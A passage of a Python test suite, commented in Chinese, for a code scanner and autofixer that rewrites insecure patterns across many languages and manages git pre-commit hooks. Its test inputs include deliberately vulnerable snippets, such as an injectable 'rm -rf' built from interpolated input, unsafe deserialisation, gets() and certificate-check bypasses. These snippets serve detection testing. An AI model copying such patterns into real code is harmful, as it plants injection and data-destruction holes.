        self.assertIn("gin.ReleaseMode", fixed)

    def test_yaml_load_becomes_safe_load(self):
        code = "import yaml\n\n\ndef f(t):\n    return yaml.load(t)\n"
        fixed, _ = self._fix("a.py", code)
        self.assertIn("yaml.safe_load(t)", fixed)

    def test_yaml_with_explicit_loader_kept(self):
        code = "import yaml\n\n\ndef f(t):\n    return yaml.load(t, Loader=yaml.SafeLoader)\n"
        fixed, report = self._fix("a.py", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_s3_acl_private(self):
        code = 'resource "x" "b" {\n  acl = "public-read"\n}\n'
        fixed, _ = self._fix("a.tf", code)
        self.assertIn('acl = "private"', fixed)

    def test_shell_drops_no_check_certificate(self):
        code = "#!/bin/bash\nset -euo pipefail\ncurl --no-check-certificate -O https://x/y\n"
        fixed, _ = self._fix("a.sh", code)
        self.assertNotIn("--no-check-certificate", fixed)
        self.assertIn("curl -O https://x/y", fixed)


class OverlapAndUndoTests(unittest.TestCase):
    """补丁冲突与撤销：改得准，也要退得回去。"""

    def test_overlapping_patches_dropped_not_corrupted(self):
        from codefix.autofix import Patch, _drop_overlaps, apply_to_line

        line = "if x == None and not y in z:"
        a = line.index("x == None")
        c = line.index("not y in z")
        patches = [
            Patch("A", "a.py", 1, a, a + len("x == None"), "x is None", "safe", ""),
            Patch("B", "a.py", 1, a + 2, a + 12, "BROKEN", "safe", ""),  # 与 A 重叠
            Patch("C", "a.py", 1, c, c + len("not y in z"), "y not in z", "safe", ""),
        ]
        kept, dropped = _drop_overlaps(patches)
        self.assertEqual([p.rule_id for p in kept], ["A", "C"])
        self.assertEqual(len(dropped), 1)
        self.assertEqual(apply_to_line(line, kept), "if x is None and y not in z:")

    def test_zero_length_inserts_do_not_conflict(self):
        from codefix.autofix import Patch, _drop_overlaps

        patches = [
            Patch("A", "a.py", 1, 5, 5, "X", "safe", ""),
            Patch("B", "a.py", 1, 5, 5, "Y", "safe", ""),
        ]
        kept, dropped = _drop_overlaps(patches)
        self.assertEqual(len(kept), 2)
        self.assertEqual(dropped, [])

    def test_undo_restores_file(self):
        from codefix.fixer import undo_last

        root = tempfile.mkdtemp(prefix="codefix-undo-")
        path = os.path.join(root, "a.py")
        original = "if x == None:\n    pass\n"
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(original)
        cfg = ScanConfig(root=root, exts=(".py",), jobs=1, duplication=False)
        apply_fixes(scan(cfg), cfg, dry_run=False)
        with open(path, "r", encoding="utf-8") as fh:
            self.assertIn("x is None", fh.read())

        stamp, restored = undo_last(root)
        self.assertTrue(stamp)
        self.assertEqual(restored, ["a.py"])
        with open(path, "r", encoding="utf-8") as fh:
            self.assertEqual(fh.read(), original)

    def test_undo_without_backup_is_noop(self):
        from codefix.fixer import undo_last

        root = tempfile.mkdtemp(prefix="codefix-nobak-")
        stamp, restored = undo_last(root)
        self.assertEqual((stamp, restored), ("", []))

    # ------------------------------------------------------ 多批次管理
    def _make_batches(self, root: str) -> list[str]:
        """在同一目录连做两次修复，返回两批的批次号。"""
        path = os.path.join(root, "a.py")
        stamps: list[str] = []
        for text in ("if x == None:\n    pass\n", "if y != None:\n    pass\n"):
            with open(path, "w", encoding="utf-8", newline="\n") as fh:
                fh.write(text)
            cfg = ScanConfig(root=root, exts=(".py",), jobs=1, duplication=False)
            report = apply_fixes(scan(cfg), cfg, dry_run=False)
            stamps.append(os.path.basename(report.backup_dir))
        return stamps

    def test_same_second_runs_get_distinct_stamps(self):
        root = tempfile.mkdtemp(prefix="codefix-stamp-")
        first, second = self._make_batches(root)
        self.assertNotEqual(first, second, "同一秒内两次修复不能共用一个批次目录")

    def test_backup_info_newest_first(self):
        from codefix.fixer import backup_info

        root = tempfile.mkdtemp(prefix="codefix-info-")
        first, second = self._make_batches(root)
        info = backup_info(root)
        self.assertEqual([i["stamp"] for i in info], [second, first])
        self.assertEqual(info[0]["files"], ["a.py"])
        self.assertEqual(info[0]["count"], 1)

    def test_undo_specific_stamp_restores_that_batch(self):
        from codefix.fixer import backup_info, undo_stamp

        root = tempfile.mkdtemp(prefix="codefix-pick-")
        first, second = self._make_batches(root)
        # 第一批的备份是"第一批动手之前"的原文件，回滚它就把文件还原到那个状态
        restored = undo_stamp(root, first)
        self.assertEqual(restored, ["a.py"])
        with open(os.path.join(root, "a.py"), encoding="utf-8") as fh:
            text = fh.read()
        self.assertEqual(text, "if x == None:\n    pass\n")
        self.assertEqual([i["stamp"] for i in backup_info(root)], [second])

    def test_undo_unknown_stamp_raises(self):
        from codefix.fixer import undo_stamp

        root = tempfile.mkdtemp(prefix="codefix-badstamp-")
        self._make_batches(root)
        with self.assertRaises(ValueError):
            undo_stamp(root, "19700101-000000")


class PrecisionTests(unittest.TestCase):
    """压误报的三道机制：文档字符串屏蔽、字符串内容屏蔽、AST 语义判定。"""

    def test_docstring_examples_not_reported(self):
        code = (
            '"""模块说明。\n'
            "\n"
            "示例：if x == None: 这种写法是错的，应该用 is None。\n"
            '也不要用 open("f") 不带编码。\n'
            '"""\n'
            "\n"
            "\n"
            "def ok(x):\n"
            "    return x is None\n"
        )
        rules = {i.rule_id for i in scan_text("a.py", code).issues}
        self.assertNotIn("PY-BUG-004", rules)
        self.assertNotIn("PY-BUG-006", rules)

    def test_string_literal_content_not_reported(self):
        code = 'MSG = "不要写 x == None，也不要写 not y in z"\n'
        rules = {i.rule_id for i in scan_text("a.py", code).issues}
        self.assertNotIn("PY-BUG-004", rules)
        self.assertNotIn("PY-BUG-013", rules)

    def test_block_comment_content_not_reported(self):
        code = "/* 示例：if (a == b) 是松散比较 */\nfunction f(a, b) { return a === b; }\n"
        rules = {i.rule_id for i in scan_text("a.js", code).issues}
        self.assertNotIn("JS-BUG-001", rules)

    def test_return_in_finally_detected(self):
        code = "def f():\n    try:\n        g()\n    finally:\n        return 1\n"
        self.assertIn("PY-BUG-008", {i.rule_id for i in scan_text("a.py", code).issues})

    def test_normal_finally_not_reported(self):
        code = "def f():\n    try:\n        g()\n    finally:\n        cleanup()\n"
        self.assertNotIn("PY-BUG-008", {i.rule_id for i in scan_text("a.py", code).issues})

    def test_break_in_finally_detected(self):
        code = (
            "def f(x):\n"
            "    for i in x:\n"
            "        try:\n"
            "            g(i)\n"
            "        finally:\n"
            "            break\n"
        )
        self.assertIn("PY-BUG-008", {i.rule_id for i in scan_text("a.py", code).issues})

    # -------------------------------------------------- open 缺 encoding
    def test_open_with_encoding_after_nested_call_not_reported(self):
        # 正则版会因为 `[^)]*` 在 os.path.join 的 `)` 处断掉而误报
        code = (
            "import os\n\n\n"
            "def load(d):\n"
            '    with open(os.path.join(d, "a.txt"), "r", encoding="utf-8") as fh:\n'
            "        return fh.read()\n"
        )
        self.assertNotIn("PY-BUG-006", {i.rule_id for i in scan_text("a.py", code).issues})

    def test_open_without_encoding_reported(self):
        code = 'def load(p):\n    with open(p, "r") as fh:\n        return fh.read()\n'
        self.assertIn("PY-BUG-006", {i.rule_id for i in scan_text("a.py", code).issues})

    def test_open_binary_mode_not_reported(self):
        code = 'def load(p):\n    with open(p, "rb") as fh:\n        return fh.read()\n'
        self.assertNotIn("PY-BUG-006", {i.rule_id for i in scan_text("a.py", code).issues})

    def test_os_open_not_reported(self):
        # os.open 是 fd 版接口，本来就没有 encoding 参数
        code = "import os\n\n\ndef f(p):\n    return os.open(p, os.O_RDONLY)\n"
        self.assertNotIn("PY-BUG-006", {i.rule_id for i in scan_text("a.py", code).issues})

    def test_open_with_variable_mode_not_reported(self):
        # mode 是变量时判断不了，宁可不报
        code = 'def load(p, mode):\n    with open(p, mode) as fh:\n        return fh.read()\n'
        self.assertNotIn("PY-BUG-006", {i.rule_id for i in scan_text("a.py", code).issues})


class HookScriptTests(unittest.TestCase):
    """钩子脚本生成：纯函数，不碰磁盘，先把字符串本身钉死。"""

    def test_check_script_shape(self):
        from codefix.hooks import MODE_MARK, render_script

        script = render_script("/usr/bin/python3", "/opt/codefix.py")
        self.assertTrue(script.startswith("#!/bin/sh\n"))
        self.assertIn("codefix-managed-hook", script)
        self.assertIn(f"{MODE_MARK} check", script)
        self.assertIn("PY='/usr/bin/python3'", script)
        self.assertIn("CF='/opt/codefix.py'", script)
        self.assertIn("fix --staged --check --brief", script)
        self.assertTrue(script.rstrip().endswith("exit 0"))
        # 路径必须带引号，不然装到 "Program Files" 这种目录里就散架了
        self.assertIn('"$PY" "$CF"', script)
        self.assertNotIn('$PY $CF', script)

    def test_autofix_script_writes_and_restages(self):
        from codefix.hooks import MODE_MARK, render_script

        script = render_script("python", "cf.py", mode="autofix")
        self.assertIn(f"{MODE_MARK} autofix", script)
        self.assertIn("fix --staged --write --restage --brief", script)
        # autofix 不该再打"提交被拦下"那套文案
        self.assertNotIn("提交被拦下", script)

    def test_gate_line_added(self):
        from codefix.hooks import GATE_MARK, render_script

        script = render_script("python", "cf.py", gate="critical")
        self.assertIn(f"{GATE_MARK} critical", script)
        self.assertIn("scan --staged --fail-on critical --min-confidence confirmed", script)

    def test_no_gate_by_default(self):
        from codefix.hooks import render_script

        self.assertNotIn("--fail-on", render_script("python", "cf.py"))

    def test_path_with_quote_is_escaped(self):
        from codefix.hooks import render_script

        script = render_script("/tmp/o'brien/python", "/tmp/a'b/cf.py")
        self.assertIn(r"PY='/tmp/o'\''brien/python'", script)
        self.assertIn(r"CF='/tmp/a'\''b/cf.py'", script)
        # 单引号总数必须是偶数，否则脚本本身语法就错了
        self.assertEqual(script.count("'") % 2, 0)

    def test_unknown_mode_rejected(self):
        from codefix.hooks import HookError, render_script

        with self.assertRaises(HookError):
            render_script("python", "cf.py", mode="yolo")

    def test_script_is_sh_parseable(self):
        """真拿 sh 解析一遍 —— 生成器出语法错是最难查的失败。"""
        import shutil
        import subprocess

        sh = shutil.which("sh")
        if not sh:
            self.skipTest("没有 sh")
        from codefix.hooks import render_script

        root = tempfile.mkdtemp(prefix="codefix-hook-syn-")
        path = os.path.join(root, "hook.sh")
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(render_script("python", os.path.join(root, "nope.py"), gate="major"))
        proc = subprocess.run([sh, "-n", path], capture_output=True, text=True)
        self.assertEqual(proc.returncode, 0, proc.stderr)


@unittest.skipUnless(shutil.which("git"), "需要 git")
class HookInstallTests(unittest.TestCase):
    """安装/卸载/状态：都在临时 git 仓库里真跑一遍。"""

    def setUp(self):
        self.root = tempfile.mkdtemp(prefix="codefix-hook-")
        subprocess.run(
            ["git", "init", "-q", self.root],
            capture_output=True, text=True, timeout=60,
        )
        self.hooks_dir = os.path.join(self.root, ".git", "hooks")
        self.hook = os.path.join(self.hooks_dir, "pre-commit")
        self.legacy = os.path.join(self.hooks_dir, "pre-commit.codefix-legacy")

    def _write_hook(self, path, body):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(body)

    def test_install_creates_managed_hook(self):
        from codefix.hooks import install, is_managed

        info = install(self.root, python="python", entry="/x/codefix.py")
        self.assertTrue(os.path.exists(self.hook))
        self.assertTrue(is_managed(self.hook))
        self.assertFalse(info["chained"])
        self.assertEqual(info["mode"], "check")
        self.assertTrue(info["exclude"], "应该写 .git/info/exclude")

    def test_status_reports_mode_and_gate(self):
        from codefix.hooks import install, status

        install(self.root, python="python", entry="/x/codefix.py", mode="autofix", gate="major")
        info = status(self.root)
        self.assertTrue(info["installed"])
        self.assertTrue(info["managed"])
        self.assertEqual(info["mode"], "autofix")
        self.assertEqual(info["gate"], "major")
        self.assertTrue(info["excluded"])

    def test_status_before_install(self):
        from codefix.hooks import status

        info = status(self.root)
        self.assertTrue(info["git"])
        self.assertFalse(info["installed"])

    def test_foreign_hook_is_chained_not_lost(self):
        from codefix.hooks import install

        self._write_hook(self.hook, "#!/bin/sh\necho mine\n")
        info = install(self.root, python="python", entry="/x/codefix.py")
        self.assertTrue(info["chained"])
        self.assertTrue(os.path.exists(self.legacy))
        with open(self.legacy, encoding="utf-8") as fh:
            self.assertIn("echo mine", fh.read())
        # 新钩子里要有跑旧钩子的那一行
        with open(self.hook, encoding="utf-8") as fh:
            self.assertIn("pre-commit.codefix-legacy", fh.read())

    def test_leftover_legacy_needs_force(self):
        from codefix.hooks import HookError, install

        self._write_hook(self.hook, "#!/bin/sh\necho mine\n")
        self._write_hook(self.legacy, "#!/bin/sh\necho stale\n")
        with self.assertRaises(HookError):
            install(self.root, python="python", entry="/x/codefix.py")
        install(self.root, python="python", entry="/x/codefix.py", force=True)
        with open(self.legacy, encoding="utf-8") as fh:
            self.assertIn("echo mine", fh.read())  # 覆盖的是遗留备份，不是当前钩子

    def test_reinstall_over_own_hook_keeps_no_legacy(self):
        from codefix.hooks import install, status

        install(self.root, python="python", entry="/x/codefix.py")
        info = install(self.root, python="python", entry="/x/codefix.py", mode="autofix")
        self.assertFalse(info["chained"])
        self.assertFalse(status(self.root)["legacy"])

    def test_uninstall_restores_foreign_hook(self):
        from codefix.hooks import install, status, uninstall

        self._write_hook(self.hook, "#!/bin/sh\necho mine\n")
        install(self.root, python="python", entry="/x/codefix.py")
        info = uninstall(self.root)
        self.assertTrue(info["removed"])
        self.assertTrue(info["restored"])
        with open(self.hook, encoding="utf-8") as fh:
            self.assertIn("echo mine", fh.read())
        self.assertFalse(os.path.exists(self.legacy))
        info = status(self.root)
        self.assertTrue(info["installed"])  # 文件还在，只是换回了别人的
        self.assertFalse(info["managed"])

    def test_uninstall_without_hook_is_noop(self):
        from codefix.hooks import uninstall

        info = uninstall(self.root)
        self.assertFalse(info["removed"])
        self.assertFalse(info["restored"])

    def test_uninstall_leaves_foreign_hook_alone(self):
        from codefix.hooks import uninstall

        self._write_hook(self.hook, "#!/bin/sh\necho mine\n")
        info = uninstall(self.root)
        self.assertFalse(info["removed"])
        self.assertTrue(os.path.exists(self.hook))

    def test_exclude_is_idempotent(self):
        from codefix.hooks import BACKUP_DIR, add_exclude, install

        install(self.root, python="python", entry="/x/codefix.py")
        add_exclude(self.root)
        add_exclude(self.root)
        path = os.path.join(self.root, ".git", "info", "exclude")
        with open(path, encoding="utf-8") as fh:
            self.assertEqual(fh.read().count(BACKUP_DIR), 1)

    def test_exclude_preserves_existing_lines(self):
        from codefix.hooks import add_exclude

        path = os.path.join(self.root, ".git", "info", "exclude")
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write("# 我自己写的\n*.local")  # 故意不留末尾换行
        add_exclude(self.root)
        with open(path, encoding="utf-8") as fh:
            text = fh.read()
        self.assertIn("*.local", text)
        self.assertIn(".codefix-backup/", text)
        self.assertNotIn("*.local# codefix", text)  # 不能粘到上一行去

    def test_uninstall_cleans_exclude(self):
        from codefix.hooks import install, uninstall

        install(self.root, python="python", entry="/x/codefix.py")
        info = uninstall(self.root)
        self.assertTrue(info["exclude_cleaned"])
        path = os.path.join(self.root, ".git", "info", "exclude")
        with open(path, encoding="utf-8") as fh:
            self.assertNotIn(".codefix-backup/", fh.read())

    def test_non_repo_raises(self):
        from codefix.hooks import HookError, install, uninstall

        plain = tempfile.mkdtemp(prefix="codefix-notrepo-")
        with self.assertRaises(HookError):
            install(plain, python="python", entry="/x/codefix.py")
        with self.assertRaises(HookError):
            uninstall(plain)

    def test_git_hooks_dir_honours_core_hookspath(self):
        from codefix.hooks import git_hooks_dir

        custom = os.path.join(self.root, "myhooks")
        os.makedirs(custom, exist_ok=True)
        subprocess.run(
            ["git", "config", "core.hooksPath", custom],
            cwd=self.root, capture_output=True, text=True, timeout=30,
        )
        self.assertEqual(os.path.normcase(git_hooks_dir(self.root)), os.path.normcase(custom))


class FourthWaveFixerTests(unittest.TestCase):
    """第四批修复器：HTML 属性、Buffer、C# 重抛、Java 捕获、C gets、PHP 松散比较、http。"""

    def _fix(self, filename: str, content: str, tier: str = "review") -> tuple[str, object]:
        root = tempfile.mkdtemp(prefix="codefix-autofix4-")
        path = os.path.join(root, filename)
        with open(path, "w", encoding="utf-8", newline="") as fh:
            fh.write(content)
        ext = os.path.splitext(filename)[1]
        cfg = ScanConfig(root=root, exts=(ext,), jobs=1, duplication=False)
        report = apply_fixes(scan(cfg), cfg, dry_run=False, tier=tier)
        with open(path, "r", encoding="utf-8", newline="") as fh:
            return fh.read(), report

    # ---------------------------------------------------------- target=_blank
    def test_blank_link_gets_noopener(self):
        fixed, _ = self._fix("a.html", '<a href="/x" target="_blank">open</a>\n')
        self.assertIn('target="_blank" rel="noopener"', fixed)

    def test_blank_link_merges_into_existing_rel(self):
        fixed, _ = self._fix("a.html", '<a href="/x" target="_blank" rel="nofollow">open</a>\n')
        self.assertIn('rel="nofollow noopener"', fixed)
        self.assertEqual(fixed.count("rel="), 1, "不能变成两个 rel 属性")

    def test_blank_link_with_noopener_untouched(self):
        code = '<a href="/x" target="_blank" rel="noopener noreferrer">open</a>\n'
        fixed, report = self._fix("a.html", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_blank_link_rel_before_target_left_alone(self):
        # rel 在 target 前面时，规则仍会报；往里追加也改不干净，索性不修
        code = '<a href="/x" rel="nofollow" target="_blank">open</a>\n'
        fixed, report = self._fix("a.html", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_skip_reason_is_specific_not_generic(self):
        """修复器主动放弃时要给具体原因，"写法不在范围内"这种话术对用户没用。"""
        from codefix.autofix import plan

        code = '<a href="/x" rel="nofollow" target="_blank">open</a>\n'
        report = plan(scan_text("a.html", code).issues,
                      {"a.html": code.split("\n")}, tier="review")
        self.assertEqual(report.patches, {})
        self.assertEqual(len(report.skipped), 1)
        self.assertIn("属性顺序", report.skipped[0].reason)

    # ---------------------------------------------------------- Buffer
    def test_buffer_alloc_unsafe_becomes_alloc(self):
        fixed, _ = self._fix("a.js", "const b = Buffer.allocUnsafe(16);\n")
        self.assertIn("Buffer.alloc(16)", fixed)
        self.assertNotIn("allocUnsafe", fixed)

    def test_buffer_alloc_unsafe_slow_untouched(self):
        code = "const b = Buffer.allocUnsafeSlow(16);\n"
        fixed, report = self._fix("a.js", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    # ---------------------------------------------------------- C# 重抛
    def test_cs_rethrow_keeps_stack(self):
        code = "try\n{\n    Run();\n}\ncatch (Exception ex)\n{\n    throw ex;\n}\n"
        fixed, _ = self._fix("a.cs", code)
        self.assertIn("    throw;", fixed)
        self.assertNotIn("throw ex;", fixed)

    def test_cs_wrapped_throw_untouched(self):
        code = ('try\n{\n    Run();\n}\ncatch (Exception ex)\n{\n'
                '    throw new InvalidOperationException("x", ex);\n}\n')
        fixed, report = self._fix("a.cs", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    # ---------------------------------------------------------- Java catch
    def test_java_catch_throwable_narrowed(self):
        code = "try {\n    run();\n} catch (Throwable t) {\n    log(t);\n}\n"
        fixed, _ = self._fix("a.java", code)
        self.assertIn("catch (Exception t)", fixed)

    def test_java_catch_exception_untouched(self):
        code = "try {\n    run();\n} catch (Exception e) {\n    log(e);\n}\n"
        fixed, report = self._fix("a.java", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    # ---------------------------------------------------------- C gets
    def test_c_gets_replaced_with_fgets(self):
        code = "#include <stdio.h>\nint main(void) {\n    char buf[64];\n    gets(buf);\n}\n"
        fixed, _ = self._fix("a.c", code)
        self.assertIn("fgets(buf, sizeof(buf), stdin);", fixed)

    def test_c_gets_with_call_argument_untouched(self):
        code = "#include <stdio.h>\nint main(void) {\n    gets(next());\n}\n"
        fixed, report = self._fix("a.c", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    # ---------------------------------------------------------- PHP 松散比较
    def test_php_magic_hash_compare_strictened(self):
        fixed, _ = self._fix("a.php", 'if ($hash == "0e123456") {\n    echo 1;\n}\n')
        self.assertIn('$hash === "0e123456"', fixed)

    def test_php_strict_compare_not_reported_again(self):
        # 规则本身也得认 ===：不然修完还报，等于把"修好了"判成"没修好"
        code = 'if ($hash === "0e123456") {\n    echo 1;\n}\n'
        fixed, report = self._fix("a.php", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)
        self.assertNotIn("PHP-BUG-001", {i.rule_id for i in scan_text("a.php", code).issues})

    def test_php_multiple_compares_left_alone(self):
        code = 'if ($n == 0 && $hash == "0e123456") {\n    echo 1;\n}\n'
        fixed, report = self._fix("a.php", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    # ---------------------------------------------------------- http → https
    def test_http_url_upgraded(self):
        fixed, _ = self._fix("a.js", 'const u = "http://api.example.com/v1";\n')
        self.assertIn("https://api.example.com/v1", fixed)

    def test_localhost_url_left_alone(self):
        # 开发环境多半没证书，改了只会把人卡住
        code = 'const u = "http://localhost:8080/v1";\n'
        fixed, report = self._fix("a.js", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_only_public_url_touched_when_both_on_one_line(self):
        code = 'const u = "http://api.example.com" + "http://localhost:8080";\n'
        fixed, _ = self._fix("a.js", code)
        self.assertIn("https://api.example.com", fixed)
        self.assertIn("http://localhost:8080", fixed)


class FifthWaveFixerTests(unittest.TestCase):
    """第五批：Ruby / Rust / Dart / PowerShell / VB.NET 的修复器，以及新语言的精度反例。"""

    def _fix(self, filename: str, content: str, tier: str = "review") -> tuple[str, object]:
        root = tempfile.mkdtemp(prefix="codefix-autofix5-")
        path = os.path.join(root, filename)
        with open(path, "w", encoding="utf-8", newline="") as fh:
            fh.write(content)
        ext = os.path.splitext(filename)[1]
        cfg = ScanConfig(root=root, exts=(ext,), jobs=1, duplication=False)
        report = apply_fixes(scan(cfg), cfg, dry_run=False, tier=tier)
        with open(path, "r", encoding="utf-8", newline="") as fh:
            return fh.read(), report

    # ---------------------------------------------------------- Ruby
    def test_ruby_yaml_load_becomes_safe_load(self):
        code = 'require "yaml"\n\ndef restore(raw)\n  YAML.load(raw)\nend\n'
        fixed, _ = self._fix("a.rb", code)
        self.assertIn("YAML.safe_load(raw)", fixed)

    def test_ruby_safe_load_untouched(self):
        code = 'require "yaml"\n\nYAML.safe_load(raw, permitted_classes: [Date])\n'
        fixed, report = self._fix("a.rb", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_ruby_digest_upgraded(self):
        code = 'require "digest"\n\nh = Digest::MD5.hexdigest(text)\n'
        fixed, _ = self._fix("a.rb", code)
        self.assertIn("Digest::SHA256.hexdigest(text)", fixed)

    def test_ruby_sha256_untouched(self):
        code = 'h = Digest::SHA256.hexdigest(text)\n'
        fixed, report = self._fix("a.rb", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    # ---------------------------------------------------------- Rust
    def test_rust_standalone_dbg_removed(self):
        code = "fn main() {\n    let v = 1;\n    dbg!(v);\n    use_it(v);\n}\n"
        fixed, _ = self._fix("a.rs", code)
        self.assertNotIn("dbg!", fixed)
        self.assertIn("use_it(v);", fixed)

    def test_rust_inline_dbg_left_alone(self):
        # 删掉整行会把 `let v =` 留下半截表达式
        code = "fn main() {\n    let v = dbg!(compute());\n}\n"
        fixed, report = self._fix("a.rs", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_rust_inline_dbg_reason_is_specific(self):
        from codefix.autofix import plan

        code = "fn main() {\n    let v = dbg!(compute());\n}\n"
        report = plan(scan_text("a.rs", code).issues, {"a.rs": code.split("\n")}, tier="review")
        self.assertEqual(report.patches, {})
        self.assertIn("跨行", report.skipped[0].reason)

    # ---------------------------------------------------------- Dart
    def test_dart_random_becomes_secure(self):
        code = "final r = Random();\n"
        fixed, _ = self._fix("a.dart", code)
        self.assertIn("Random.secure()", fixed)

    def test_dart_random_secure_untouched(self):
        code = "final r = Random.secure();\n"
        fixed, report = self._fix("a.dart", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    # ---------------------------------------------------------- PowerShell
    def test_ps_skip_cert_removed(self):
        code = "Invoke-WebRequest -Uri $u -SkipCertificateCheck\n"
        fixed, _ = self._fix("a.ps1", code)
        self.assertEqual(fixed.strip(), "Invoke-WebRequest -Uri $u")

    def test_ps_other_params_kept(self):
        code = "Invoke-WebRequest -Uri $u -Headers @{ 'X' = '1' }\n"
        fixed, report = self._fix("a.ps1", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    # ---------------------------------------------------------- VB.NET
    def test_vb_throw_ex_removed(self):
        code = "Try\n    Work()\nCatch ex As Exception\n    Throw ex\nEnd Try\n"
        fixed, _ = self._fix("a.vb", code)
        self.assertIn("    Throw\n", fixed)
        self.assertNotIn("Throw ex", fixed)

    def test_vb_throw_new_untouched(self):
        code = 'Try\n    Work()\nCatch ex As Exception\n    Throw New InvalidOperationException("x", ex)\nEnd Try\n'
        fixed, report = self._fix("a.vb", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    # ---------------------------------------------------------- 新语言的精度反例
    def test_elixir_system_cmd_not_reported(self):
        # System.cmd 直接 exec、不走 shell，报它就是冤枉好代码
        code = 'System.cmd("ls", ["-l", dir])\n'
        self.assertNotIn("EX-SEC-002", {i.rule_id for i in scan_text("a.ex", code).issues})

    def test_elixir_os_cmd_reported(self):
        code = ":os.cmd('rm -rf #{dir}')\n"
        self.assertIn("EX-SEC-002", {i.rule_id for i in scan_text("a.ex", code).issues})

    def test_rust_safe_command_not_reported(self):
        code = 'Command::new("ls").arg("-l").arg(dir).output()\n'
        self.assertNotIn("RS-SEC-001", {i.rule_id for i in scan_text("a.rs", code).issues})

    def test_perl_eval_block_not_reported(self):
        # eval { } 是异常捕获，不是字符串 eval
        code = 'eval { die "boom" };\n'
        self.assertNotIn("PL-SEC-002", {i.rule_id for i in scan_text("a.pl", code).issues})

    def test_perl_three_arg_open_not_reported(self):
        code = 'open(my $fh, "<", $file) or die "no";\n'
        self.assertNotIn("PL-SEC-003", {i.rule_id for i in scan_text("a.pl", code).issues})

    def test_r_system_time_not_reported(self):
        # system.time() 是计时函数，不是执行命令
        code = "t <- system.time(f())\n"
        self.assertNotIn("R-SEC-002", {i.rule_id for i in scan_text("a.r", code).issues})


class SixthWaveFixerTests(unittest.TestCase):
    """第六批：Erlang / Zig 的修复器，以及 Groovy / Haskell / Clojure / Erlang /
    F# / Zig / Pascal / OCaml / Julia 的精度反例。"""

    def _fix(self, filename: str, content: str, tier: str = "review") -> tuple[str, object]:
        root = tempfile.mkdtemp(prefix="codefix-autofix6-")
        path = os.path.join(root, filename)
        with open(path, "w", encoding="utf-8", newline="") as fh:
            fh.write(content)
        ext = os.path.splitext(filename)[1]
        cfg = ScanConfig(root=root, exts=(ext,), jobs=1, duplication=False)
        report = apply_fixes(scan(cfg), cfg, dry_run=False, tier=tier)
        with open(path, "r", encoding="utf-8", newline="") as fh:
            return fh.read(), report

    # ---------------------------------------------------------- Erlang
    def test_erl_binary_to_term_gets_safe(self):
        code = "-module(w).\nload(Bin) ->\n    binary_to_term(Bin).\n"
        fixed, _ = self._fix("w.erl", code)
        self.assertIn("binary_to_term(Bin, [safe]).", fixed)

    def test_erl_nested_arg_left_alone(self):
        # 括号里还有一层调用，硬插 [safe] 会落进里层括号
        code = "-module(w).\nload(Bin) ->\n    binary_to_term(decrypt(Bin)).\n"
        fixed, report = self._fix("w.erl", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_erl_nested_arg_reason_is_specific(self):
        from codefix.autofix import plan

        code = "-module(w).\nload(Bin) ->\n    binary_to_term(decrypt(Bin)).\n"
        report = plan(scan_text("w.erl", code).issues, {"w.erl": code.split("\n")}, tier="review")
        self.assertEqual(report.patches, {})
        self.assertIn("括号", report.skipped[0].reason)

    def test_erl_safe_option_not_reported(self):
        # 加了 [safe] 就不该再报，否则会诱导人重复插
        code = "load(Bin) ->\n    binary_to_term(Bin, [safe]).\n"
        self.assertNotIn("ERL-SEC-002", {i.rule_id for i in scan_text("w.erl", code).issues})

    def test_erl_existing_atom_not_reported(self):
        code = "key(Name) ->\n    list_to_existing_atom(Name).\n"
        self.assertNotIn("ERL-SEC-003", {i.rule_id for i in scan_text("w.erl", code).issues})

    # ---------------------------------------------------------- Zig
    def test_zig_runtime_safety_line_removed(self):
        code = "pub fn f(x: i32) i32 {\n    @setRuntimeSafety(false);\n    return x *% 2;\n}\n"
        fixed, _ = self._fix("a.zig", code)
        self.assertNotIn("@setRuntimeSafety", fixed)
        self.assertIn("return x *% 2;", fixed)

    def test_zig_runtime_safety_inline_left_alone(self):
        # 同一行还有别的语句，删整行会丢逻辑
        code = "pub fn f(x: i32) i32 {\n    @setRuntimeSafety(false); return x *% 2;\n}\n"
        fixed, report = self._fix("a.zig", code)
        self.assertEqual(fixed, code)
        self.assertEqual(report.total_patches, 0)

    def test_zig_error_return_not_reported(self):
        code = "pub fn f(n: i32) !i32 {\n    if (n <= 0) return error.Neg;\n    return n;\n}\n"
        self.assertNotIn("ZIG-BUG-001", {i.rule_id for i in scan_text("a.zig", code).issues})

    # ---------------------------------------------------------- Groovy
    def test_groovy_string_execute_reported(self):
        code = 'def run() {\n    return "tar -czf /tmp/a.tgz .".execute()\n}\n'
        self.assertIn("GRV-SEC-002", {i.rule_id for i in scan_text("a.groovy", code).issues})

    def test_groovy_task_execute_not_reported(self):
        # task.execute() 是 Gradle 自己的方法，跟 shell 无关
        code = "task build {\n    doLast {\n        tasks.test.execute()\n    }\n}\n"
        self.assertNotIn("GRV-SEC-002", {i.rule_id for i in scan_text("build.gradle", code).issues})

    def test_gradle_extension_maps_to_groovy(self):
